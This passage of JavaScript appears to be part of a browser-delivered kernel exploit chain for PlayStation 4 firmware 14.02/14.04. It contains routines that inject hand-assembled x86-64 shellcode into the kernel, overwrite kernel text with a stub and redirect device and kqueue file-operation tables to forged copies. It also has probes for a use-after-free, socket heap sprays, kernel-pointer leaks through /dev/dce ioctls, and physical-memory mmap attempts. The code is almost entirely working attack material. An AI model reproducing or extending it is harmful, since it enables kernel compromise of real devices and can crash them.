  return { ok: rv === 0, core: core, allowed: allowed.join(","), note: "setaffinity rv=" + rv };
}

const PADDING = 0x0b3a300;
const OFF_STUB = 0x100, OFF_DEVS = 0x110, OFF_QUEUES = 0x170;
const RET0 = 0x00c3c031;

function rehangRing0(k, room, ofs, list, from, copy) {
  if (!list.length || list.length > 256 || !from) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49b9").qw(from);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
  c.hex("4d895308").hex("ffc0").hex("ebda");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function countOffRing0(k, room, ofs, list, copy) {
  if (!list.length || list.length > 256) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
  c.hex("ffc0").hex("ebde");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function teardown(k, kbase, ofs, devs, queues, room) {
  const kat = function (rva) { return plus(kbase, rva); };
  const fileOf = function (fd) { return k.read_v(plus(ofs, fd * 8)); };

  const stub = kat(PADDING + OFF_STUB);
  const dtab = kat(PADDING + OFF_DEVS);
  const qtab = kat(PADDING + OFF_QUEUES);

  say("[t] reading the padding at " + text(stub));
  const there = k.read_v(stub);
  if (!there) { say("[t] kernel text not readable at " + text(stub)); return false; }
  say("[t] it holds " + text(there));
  if ((there.low >>> 0) === (RET0 >>> 0)) {
    say("[t] the stub is already there from an earlier run");
  } else if (isZero(there)) {
    if (!k.write_v(stub, v(RET0, 0))) { say("[t] kernel text not writable"); return false; }
    const back = k.read_v(stub);
    if (!back || (back.low >>> 0) !== (RET0 >>> 0)) { say("[t] the stub did not stick"); return false; }
  } else {
    say("[t] something else is at " + text(stub) + ": " + text(there)); return false;
  }

  const clone = function (from, to, what) {
    for (let i = 0; i <= 10; i++) {
      let q = k.read_v(plus(from, i * 8));
      if (!q) { say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16)); return false; }
      if (i === 7) q = stub;
      if (!k.write_v(plus(to, i * 8), q)) { say("[t] " + what + " not writable"); return false; }
    }
    const c = k.read_v(plus(to, 0x38));
    return c !== null && same(c, stub);
  };

  const original = function (list, copy) {
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      if (f && inHeap(f)) {
        const cur = k.read_v(plus(f, 0x08));
        if (cur && inText(cur) && !same(cur, copy)) return cur;
      }
    }
    return null;
  };
  const ready = function (copy) {
    const c = k.read_v(plus(copy, 0x38));
    return c !== null && same(c, stub);
  };
  const rehang = function (list, from, copy) {
    let moved = 0;
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (cur && same(cur, copy)) moved++;
      else if (cur && from && same(cur, from) && k.write_v(plus(f, 0x08), copy)) moved++;
    }
    return moved;
  };

  say("[t] looking for the device table across " + devs.length + " handles");
  const devOps = original(devs, dtab);
  if (devOps) {
    if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
  } else if (!ready(dtab)) {
    say("[t] no device table to copy -- nothing done"); return false;
  }
  let moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
  if (moved === null) { say("[t] rehanging one at a time"); moved = rehang(devs, devOps, dtab); }
  say("[t] " + moved + " of " + devs.length + " handles on the copy");

  let movedq = 0;
  if (queues && queues.length) {
    const qOps = original(queues, qtab);
    if (qOps && !same(qOps, devOps || qtab)) {
      if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
    } else if (ready(qtab)) movedq = queues.length;
  }
  say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");

  let notes = 0;
  for (let i = 0; queues && i < queues.length; i++) {
    const f = fileOf(queues[i]);
    if (!f || !inHeap(f)) continue;
    const kq = k.read_v(f);
    if (!kq || !inHeap(kq)) continue;
    const w = k.read_v(plus(kq, 0xa0));
    if (!w) continue;
    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  // The probe is called directly, not via attempt(), so it must do its own
  // firmware detection -- otherwise a 14.04 console would take the 14.02
  // /dev/dipsw path and report false blockers.
  const _pua = (typeof navigator !== "undefined" && navigator.userAgent) || "";
  if (/PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(_pua) ||
      (typeof location !== "undefined" && location.hash && location.hash.indexOf("fw1404") !== -1)) {
    _is1404 = true;
  }
  const out = { ok: false, reasons: [] };
  const no = function (why) { out.reasons.push(why); };

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  for (let i = 0; i < PROBE_NODES.length; i++) {
    const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (fd >= 0) { node = PROBE_NODES[i]; break; }
  }
  out.probeNode = node;
  if (!node) no("no usable device node for the probe descriptor");

  const held = [];
  if (!_is1404) {
    // 14.02: gate on dipsw clone-hold (take() used APM path)
    for (let i = 0; i < 20; i++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd < 0) break;
      held.push(fd);
    }
    out.apm = held.length ? (held.length + " clones held") : ("refused, errno " + host().errno());
    if (!held.length) no("/dev/dipsw cannot be opened in this sandbox");
  } else {
    // 14.04: take() uses pipe+dup UAF — dipsw not needed
    out.apm = "skipped (14.04 pipe-based path)";
    say("[probe] 14.04: skipping dipsw clone-hold check — pipe+dup UAF path");
  }

  // dipsw has no numbered unit nodes; verify we can open the base path 3+ times.
  let multiOpen = 0;
  const multiTemps = [];
  if (!_is1404) {
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiOpen++; multiTemps.push(fd); }
      else break;
    }
    for (let i = 0; i < multiTemps.length; i++) sc(S.close, multiTemps[i]);
  } else {
    multiOpen = 4; // pipe-based path doesn't need dipsw multi-open
  }
  out.units = multiOpen;
  out.unitList = multiOpen >= 3 ? ("base-path x" + multiOpen) : ("only " + multiOpen);
  out.unitRefused = multiOpen >= 3 ? "-" : ("multi-open failed at " + multiOpen);
  if (multiOpen < 3) no("only " + multiOpen + " simultaneous dipsw opens (need 3+)");

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const fertig = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { fertig.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { fertig.length = 0; break; }
      }
      if (fertig.length) {
        host().runPrepared(fertig[0]);
        t0 = performance.now();
        for (let i = 0; i < fertig.length; i++) host().runPrepared(fertig[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + fertig.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  say("probe libc   " + out.libc);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe apm    " + out.apm + ", node " + out.probeNode);
  say("probe units  " + out.units + " open: " + out.unitList);
  say("probe refused " + out.unitRefused);
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  say("probe SHOTS  " + out.units + " units, a run needs 3");
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

/* ---------------------------------------------------------------- dce probe
 *
 * Non-destructive reachability / leak / timing probe for /dev/dce.
 *
 * Why: the 14.04 kernel stage still stops at [1] leak (no kernel base), and
 * the kqueue-device route is closed. /dev/dce is the one real cdevsw the
 * WebProcess can open (I274). Its ioctl entry 0x50d6a0 dispatches fixed-size
 * commands (I275), and the _IOR/_IOWR ones copy kernel state back out. A
 * copyout that carries a canonical kernel pointer is a base leak that needs
 * no UAF at all -- which is exactly the step the chain is missing.
 *
 * This probe opens dce, calls every command the dispatcher actually compares
 * against once with an IOC-sized buffer, records rv/errno, dumps the copyout
 * region and flags canonical pointers. It then bursts a read-only query to
 * measure the tightest window the batch primitive can reach, and runs an
 * open/ioctl/close churn to look for instability.
 *
 * It does NOT patch the kernel, fire a UAF or execute a payload. A userland
 * probe cannot read a kernel refcount; it only measures what the sandbox
 * exposes.
 * ------------------------------------------------------------------------ */

/* Only commands with an explicit compare in 0x50d6a0. Values the dispatcher
 * merely uses as binary-search pivots (0x80288207, 0xC020820D, 0xC0488203)
 * are deliberately left out: they fall through to EINVAL and prove nothing. */
const DCE_IOCTLS = [
  0x80088209,   // IOW 8   -- unprivileged setter, value taken from [data]
  0x80288208,   // IOW 40  -- unprivileged query path 0xcab94110
  0x40808214,   // IOR 128 -- privileged (bit 62) -> 0xcaba37d0
  0x8DE88211,   // IOW 3560-- privileged -> 0xcaba2f20
  0xC004820D,   // IOWR 4  -- privileged -> 0xcab9b6b0
  0xC0188213,   // IOWR 24 -- privileged -> 0xcaba2b10
  0xC020820E,   // IOWR 32 -- privileged -> 0xcab9c120
  0xC020820F,   // IOWR 32 -- privileged -> 0xcab9b960
  0xC0A8820C,   // IOWR 168-- privileged -> 0xcab9b0c0
  0xC0488204,   // IOWR 72 -- unprivileged -> 0xcaba3eb0
  0xC0588212,   // IOWR 88 -- selector path; copyouts two qwords on success
];

function iocLen(cmd) { return (cmd >>> 16) & 0x3fff; }
function iocDir(cmd) {
  const d = (cmd >>> 30) & 3;
  return d === 0 ? "VOID" : d === 1 ? "IOR" : d === 2 ? "IOW" : "IOWR";
}
function perfNow() {
  return (typeof performance !== "undefined" && performance.now) ? performance.now() : Date.now();
}
function hexPreview(u8, n) {
  let s = "";
  const m = Math.min(n, u8.length, 64);
  for (let i = 0; i < m; i++) s += (u8[i] < 16 ? "0" : "") + u8[i].toString(16);
  return s;
}
/* Canonical kernel pointer on x86-64: top two bytes 0xff80..0xffff and a
 * non-zero low part. 8-byte aligned scan over the copyout region. */
function findKptrs(u8, len) {
  const hits = [];
  for (let o = 0; o + 8 <= len; o += 8) {
    if (u8[o + 7] !== 0xff || u8[o + 6] < 0x80) continue;
    let zero = true;
    for (let k = 0; k < 6; k++) if (u8[o + k]) { zero = false; break; }
    if (zero) continue;
    let q = "";
    for (let k = 7; k >= 0; k--) q += (u8[o + k] < 16 ? "0" : "") + u8[o + k].toString(16);
    hits.push({ off: o, q: "0x" + q });
  }
  return hits;
}

export function probeDce(ctx) {
  STATE.ctx = ctx;
  const _pua = (typeof navigator !== "undefined" && navigator.userAgent) || "";
  if (/PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(_pua) ||
      (typeof location !== "undefined" && location.hash && location.hash.indexOf("fw1404") !== -1)) {
    _is1404 = true;
  }

  const out = { ok: false, open: null, ioctls: [], leaks: [], window: null, churn: null, reasons: [] };
  say("[dce] start -- reachability/leak/timing only, no kernel writes, no UAF");

  seedStubs();
  const need = [S.open, S.close, S.ioctl];
  const missing = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) missing.push(need[i]);
  if (missing.length) {
    out.reasons.push("no libkernel stub for syscall " + missing.join(","));
    say("[dce] BLOCKED " + out.reasons[0]);
    return out;
  }

  const path = cstr("/dev/dce");
  let fd = sc(S.open, path.at, 0).i32;
  let mode = "O_RDONLY";
  if (fd < 0) { fd = sc(S.open, path.at, 2).i32; mode = "O_RDWR"; }
  const oe = host().errno();
  out.open = fd >= 0 ? (mode + " fd=" + fd) : ("refused errno=" + oe);
  say("[dce] open /dev/dce -> " + out.open);
  if (fd < 0) {
    out.reasons.push("/dev/dce cannot be opened in this sandbox");
    return out;
  }

  /* ---- command census -------------------------------------------------- */
  for (let i = 0; i < DCE_IOCTLS.length; i++) {
    const cmd = DCE_IOCTLS[i] >>> 0;
    const len = iocLen(cmd);
    const size = Math.max(len, 8) + 0x40;
    const buf = alloc(size);
    wipe(buf, size);
    /* 0xC0588212 is rejected unless [data+4] has a selector (<=0xff, high
     * nibble set). Give it selector 0x10 so the copyout path can run once.
     * It allocates one 0x630 node if the selector is new; that is the only
     * kernel allocation this probe makes, and it is not freed (d_close is a
     * no-op), so it is called once and never in the churn. */
    if (cmd === 0xC0588212) {
      buf.dv.setUint32(0, 0, true);
      buf.dv.setUint32(4, 0x10, true);
    }
    const rv = sc(S.ioctl, fd, cmd, buf.at).i32;
    const err = host().errno();
    const row = {
      cmd: "0x" + cmd.toString(16),
      dir: iocDir(cmd),
      len: len,
      rv: rv,
      errno: err,
      dump: "",
      ptrs: null,
    };
    if (len > 0 && len <= size) {
      row.dump = hexPreview(buf.u8, len);
      const hits = findKptrs(buf.u8, len);
      if (hits.length) {
        row.ptrs = hits;
        for (let h = 0; h < hits.length; h++) {
          out.leaks.push({ cmd: row.cmd, off: hits[h].off, q: hits[h].q });
        }
      }
    }
    out.ioctls.push(row);
    let line = "[dce] " + row.cmd + " " + row.dir + "/" + row.len
             + " rv=" + row.rv + " errno=" + row.errno;
    if (row.ptrs) {
      line += " LEAK";
      for (let h = 0; h < row.ptrs.length && h < 4; h++) {
        line += " +" + row.ptrs[h].off.toString(16) + "=" + row.ptrs[h].q;
      }
    } else if (row.rv === 0 && (row.dir === "IOR" || row.dir === "IOWR")) {
      line += " out=" + row.dump;
    }
    say(line);
  }

  /* ---- burst an _IOR query (kernel -> user only) ----------------------- */
  let burstRow = null;
  for (let i = 0; i < out.ioctls.length; i++) {
    if (out.ioctls[i].rv === 0 && out.ioctls[i].dir === "IOR") { burstRow = out.ioctls[i]; break; }
  }
  const hh = host();
  const ioctlStub = stubFor(S.ioctl);
  if (burstRow && hh.prepareMany && hh.runPrepared && ioctlStub) {
    const bcmd = parseInt(burstRow.cmd, 16) >>> 0;
    const blen = Math.max(burstRow.len, 8);
    const bbuf = alloc(blen);
    wipe(bbuf, blen);
    const N = 32;
    try {
      const calls = [];
      for (let i = 0; i < N; i++) calls.push([ioctlStub, [fd, bcmd, bbuf.at]]);
      const prep = hh.prepareMany(calls);
      const t0 = perfNow();
      hh.runPrepared(prep);
      const t1 = perfNow();
      out.window = { cmd: burstRow.cmd, n: N, ms: t1 - t0 };
      say("[dce] burst " + N + " x " + burstRow.cmd + " in " + (t1 - t0).toFixed(2)
          + " ms (" + ((t1 - t0) / N).toFixed(3) + " ms/call)");
    } catch (e) {
      out.window = "batch rejected: " + (e && e.message ? e.message : String(e));
      say("[dce] burst " + out.window);
    }
  } else {
    out.window = "no read-only query reached (or no batch primitive)";
    say("[dce] burst " + out.window);
  }

  /* ---- open/ioctl/close churn ----------------------------------------- */
  let probe = null;
  for (let i = 0; i < out.ioctls.length; i++) {
    if (out.ioctls[i].rv === 0 && out.ioctls[i].dir === "IOR") { probe = out.ioctls[i]; break; }
  }
  if (!probe) {
    for (let i = 0; i < out.ioctls.length; i++) {
      if (out.ioctls[i].rv === 0 && out.ioctls[i].cmd === "0x80288208") { probe = out.ioctls[i]; break; }
    }
  }
  /* Fall back to a command that always EINVALs: the churn then isolates
   * open()/close() behaviour from the device's own ioctl result. */
  if (!probe) probe = { cmd: "0x80288207", len: 0x28, rv: -1, errno: 22 };
  const pcmd = parseInt(probe.cmd, 16) >>> 0;
  const plen = Math.max(probe.len, 8);
  const pbuf = alloc(plen);
  const CY = 32;
  let anomalies = 0, opened = 0;
  const seen = {};
  const t0c = perfNow();
  for (let i = 0; i < CY; i++) {
    wipe(pbuf, plen);
    const f = sc(S.open, path.at, 0).i32;
    if (f < 0) { anomalies++; continue; }
    opened++;
    const rv = sc(S.ioctl, f, pcmd, pbuf.at).i32;
    const err = host().errno();
    const key = rv + "/" + err;
    seen[key] = (seen[key] || 0) + 1;
    if (rv !== probe.rv) anomalies++;
    else if (rv !== 0 && err !== probe.errno) anomalies++;
    sc(S.close, f);
  }
  const t1c = perfNow();
  out.churn = { n: CY, opened: opened, ms: t1c - t0c, anomalies: anomalies, outcomes: seen };
  say("[dce] churn " + CY + " x open/ioctl(" + probe.cmd + ")/close in "
      + (t1c - t0c).toFixed(2) + " ms, opened=" + opened + " anomalies=" + anomalies
      + " outcomes=" + JSON.stringify(seen));

  sc(S.close, fd);

  let reachable = 0;
  for (let i = 0; i < out.ioctls.length; i++) if (out.ioctls[i].rv === 0) reachable++;
  out.ok = out.reasons.length === 0;
  say("[dce] summary open=" + out.open + " reachable=" + reachable + "/" + out.ioctls.length
      + " leaks=" + out.leaks.length + " churn_anomalies=" + anomalies);
  if (out.leaks.length) say("[dce] LEAK CANDIDATES: " + out.leaks.length + " -- inspect /live");
  say("[dce] done (no kernel write, no UAF, no patch)");
  return out;
}

/* ---------------------------------------------------------------- surf probe
 *
 * Panic-prone reachability probe. Calls the 14.04 syscalls that carry known
 * panic sites, least dangerous first, and flushes a SYNCHRONOUS line to
 * /ag_log BEFORE each call. A kernel panic cannot return, so the last
 * "[surf] ENTER ..." line on the server is the culprit.
 *
 * It does not touch the kernel UAF, does not patch, and does not run a
 * payload. The syscalls themselves are the risk the operator accepted.
 * ------------------------------------------------------------------------ */

function syncSay(msg) {
  try { host().mark("AG", msg); } catch (e) {}
  try {
    const x = new XMLHttpRequest();
    x.open("GET", "/ag_log?m=" + encodeURIComponent(msg), false);
    x.send(null);
  } catch (e) {
    try {
      fetch("/ag_log?m=" + encodeURIComponent(msg), { keepalive: true }).catch(function () {});
    } catch (e2) {}
  }
}

/* Same libkernel stub signature seedStubs() uses, but for the probe set.
 * Uses the same 256 KB window the run-mode seeder uses (off.k_scan_stage1);
 * the first attempt used 0x8000 and found nothing, which proved nothing about
 * the stubs themselves. Records window stats so "missing" can be told apart
 * from "never looked there". */
function surfStubScan(nums) {
  const found = {};
  const c = host();
  const sp = c.p;
  const lk = c.libkernelBase;
  const limit = (c.off && c.off.k_scan_stage1) || 0x40000;
  const want = {};
  let left = 0;
  for (let i = 0; i < nums.length; i++) {
    const n = nums[i];
    if (c.stubAddr && c.stubAddr.has(n)) {
      found[n] = c.stubAddr.get(n);
      STATE.stubs[n] = found[n];
      continue;
    }
    want[n] = true;
    left++;
  }
  let cand = 0, maxn = 0;
  const high = {};
  if (lk) {
    for (let o = 0; o < limit && left > 0; o += 16) {
      const q = sp.read8(lk.add32(o));
      if ((q.low & 0x00ffffff) !== 0xc0c748) continue;
      if ((q.hi >>> 24) !== 0x49) continue;
      const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      cand++;
      if (n > maxn) maxn = n;
      if (n >= 400) high[n] = 1;
      if (want[n] && !found[n]) {
        found[n] = lk.add32(o);
        STATE.stubs[n] = lk.add32(o);
        left--;
      }
    }
  }
  const highList = Object.keys(high).map(Number).sort(function (a, b) { return a - b; }).slice(0, 80);
  STATE.surfScan = { limit: limit, candidates: cand, maxn: maxn, high: highList };
  return found;
}

/* ---------------------------------------------------------------- leak probe
 *
 * Read-only kernel-pointer hunt from the WebProcess. Uses sysctl (202) to
 * get kernel-filled structures into a USERLAND buffer, then scans that
 * buffer for canonical kernel pointers. Nothing is written to the kernel,
 * no UAF, no payload. A kernel pointer here would be an ASLR bypass input,
 * NOT kernel read/write by itself.
 * ------------------------------------------------------------------------ */

function kptrScan(u8, len) {
  const hits = findKptrs(u8, len);
  const uniq = {};
  for (let i = 0; i < hits.length; i++) uniq[hits[i].q] = 1;
  return Object.keys(uniq).slice(0, 12);
}

function sysctlProbe(tag, mib) {
  const need = [S.sysctl, S.getpid];
  for (let i = 0; i < need.length; i++) {
    if (!stubFor(need[i])) { syncSay("[leak] " + tag + " BLOCKED no stub " + need[i]); return; }
  }
  const name = alloc(mib.length * 4 + 8);
  wipe(name, name.u8.length);
  for (let i = 0; i < mib.length; i++) name.dv.setUint32(i * 4, mib[i] >>> 0, true);
  const buf = alloc(0x10000);
  wipe(buf, 0x10000);
  const lenp = alloc(8);
  lenp.dv.setUint32(0, 0x10000, true);
  syncSay("[leak] ENTER " + tag + " mib=[" + mib.join(",") + "]");
  const rv = sc(S.sysctl, name.at, mib.length, buf.at, lenp.at, 0, 0).i32;
  const outLen = lenp.dv.getUint32(0, true) >>> 0;
  const e = host().errno();
  const used = Math.min(outLen, 0x10000);
  const ptrs = kptrScan(buf.u8, used);
  let head = "";
  for (let k = 0; k < 16 && k < used; k++) head += ("0" + buf.u8[k].toString(16)).slice(-2);
  syncSay("[leak] RV " + tag + " rv=" + rv + " e=" + e + " len=" + outLen +
    " head=[" + head + "] kptrs=[" + ptrs.join(" ") + "]");
}

/* ---------------------------------------------------------------- leak2
 *
 * Reachability census of seeded-but-never-called syscalls. Each is invoked
 * with ZEROED arguments and we log only rv/errno -- no crafted buffers, no
 * valid handles, so no kernel object is modified. Residual risk: aio calls
 * with zeroed args could in principle hang the WebProcess (not the kernel).
 * ------------------------------------------------------------------------ */

/* ---------------------------------------------------------------- sock probe
 *
 * INTENTIONALLY DESTRUCTIVE FUZZ. setsockopt hands userland bytes to KERNEL
 * option handlers; malformed length/content is a classic kernel overflow.
 * This is the FIRST probe whose intended outcome can be a KERNEL PANIC.
 * Operator accepted hard-lock / cold-boot risk on 2026-12-08.
 *
 * Least -> most dangerous, 5 stages, ~19 calls. Every call is preceded by a
 * SYNCHRONOUS ENTER line, so a panic leaves the culprit as the last line on
 * the server. No UAF, no arbitrary kernel write, no payload, no patch.
 * ------------------------------------------------------------------------ */

/* ---------------------------------------------------------------- dmap probe
 *
 * READ-ONLY test of the /dev/dce d_mmap handler (rva 0x524a10), found by the
 * offline cdevsw audit. We opened this fd in probeDce but only ran ioctls --
 * mmap on it was never tried. The handler bounds offset <= 0x3ffffff and
 * maps a physical region into userland; a PROT_READ mapping could expose a
 * kernel/physical READ primitive.
 *
 * No writes to the fd, no kernel writes, no UAF, no payload, no patch.
 * PROT_READ (1) + MAP_SHARED (1) only. Offsets are 16 KB aligned.
 * ------------------------------------------------------------------------ */

/* ---------------------------------------------------------------- dmap2
 *
 * Follow-up to dmap's uniform EACCES. Hypothesis: /dev/dce must have a
 * region registered (via the 0xC0588212 create ioctl) before d_mmap will
 * map it. This probe calls the create ioctl ONCE (selector 0x10, same one
 * the earlier census used safely, rv=0), then retries PROT_READ mmap.
 *
 * Read-only apart from that one normal device ioctl (which allocates one
 * 0x630 node -- the same side effect the existing dce census already did).
 * No kernel writes via any exploit primitive, no UAF, no payload, no patch.
 * ------------------------------------------------------------------------ */

export function probeDmap2(ctx) {
  STATE.ctx = ctx;
  syncSay("[dmap2] START -- region create then PROT_READ mmap");
  seedStubs();
  const need = [S.open, S.close, S.mmap, S.ioctl];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) { syncSay("[dmap2] BLOCKED no stub " + miss.join(",")); return { ok: false }; }

  const path = cstr("/dev/dce");
  let fd = sc(S.open, path.at, 0).i32;
  if (fd < 0) fd = sc(S.open, path.at, 2).i32;
  syncSay("[dmap2] RV open /dev/dce fd=" + fd + " e=" + host().errno());
  if (fd < 0) return { ok: false };

  // 1) create/register: 0xC0588212, [data]=0, [data+4]=0x10
  const cb = alloc(0x80);
  wipe(cb, 0x80);
  cb.dv.setUint32(0, 0, true);
  cb.dv.setUint32(4, 0x10, true);
  syncSay("[dmap2] ENTER ioctl 0xC0588212 create selector=0x10");
  const crv = sc(S.ioctl, fd, 0xC0588212, cb.at).i32;
  let cpx = "";
  for (let k = 0; k < 24; k++) cpx += ("0" + cb.u8[k].toString(16)).slice(-2);
  syncSay("[dmap2] RV ioctl rv=" + crv + " e=" + host().errno() + " out=[" + cpx + "]");

  // 2) also try the two unprivileged setters that succeeded in the census
  const setters = [0x80088209, 0x80288208];
  for (let i = 0; i < setters.length; i++) {
    const b = alloc(0x80);
    wipe(b, 0x80);
    syncSay("[dmap2] ENTER ioctl 0x" + setters[i].toString(16));
    const r = sc(S.ioctl, fd, setters[i], b.at).i32;
    syncSay("[dmap2] RV ioctl 0x" + setters[i].toString(16) + " rv=" + r + " e=" + host().errno());
  }

  // 3) retry mmap across likely kernel-image physical offsets (create may
  //    have registered a region). 16 KB aligned, all below 0x4000000.
  const offsets = [0, 0x4000, 0x10000, 0x100000, 0x200000, 0x400000,
                   0x800000, 0x1000000, 0x2000000, 0x3000000,
                   0x3f00000, 0x3ffc000];
  for (let i = 0; i < offsets.length; i++) {
    const off = offsets[i];
    syncSay("[dmap2] ENTER mmap(PROT_READ,MAP_SHARED,off=0x" + off.toString(16) + ")");
    let m;
    try { m = sc(S.mmap, 0, 0x4000, 1, 1, fd, off); }
    catch (e) { syncSay("[dmap2] RV off=0x" + off.toString(16) + " EX " + e.message); continue; }
    const va = m.lo >>> 0;
    syncSay("[dmap2] RV off=0x" + off.toString(16) + " va=0x" + va.toString(16) +
      " e=" + host().errno() + " mapped=" + (va !== 0xffffffff));
    if (va !== 0xffffffff) {
      let hx = "", sigAt = -1, sigEntry = "";
      try {
        const base = v(m.lo, m.hi);
        for (let k = 0; k < 32; k++) {
          const q = host().p.read8(plus(base, k * 8));
          hx += ("00000000" + q.low.toString(16)).slice(-8) +
                ("00000000" + q.hi.toString(16)).slice(-8);
        }
        /* Scan this 16 KB page for the verified 14.04 kernel ELF header:
           bytes 7f 45 4c 46 02 01 01 09 -> qword 0x09010102464c457f. If
           found, report e_entry (ELF+0x18) so the image address is explicit. */
        for (let o = 0; o + 8 <= 0x4000; o += 8) {
          let q;
          try { q = host().p.read8(plus(base, o)); } catch (e2) { break; }
          if ((q.low >>> 0) === 0x464c457f && (q.hi >>> 0) === 0x09010102) {
            sigAt = o;
            try {
              const en = host().p.read8(plus(base, o + 0x18));
              sigEntry = ("00000000" + en.low.toString(16)).slice(-8) +
                         ("00000000" + en.hi.toString(16)).slice(-8);
            } catch (e3) {}
            break;
          }
        }
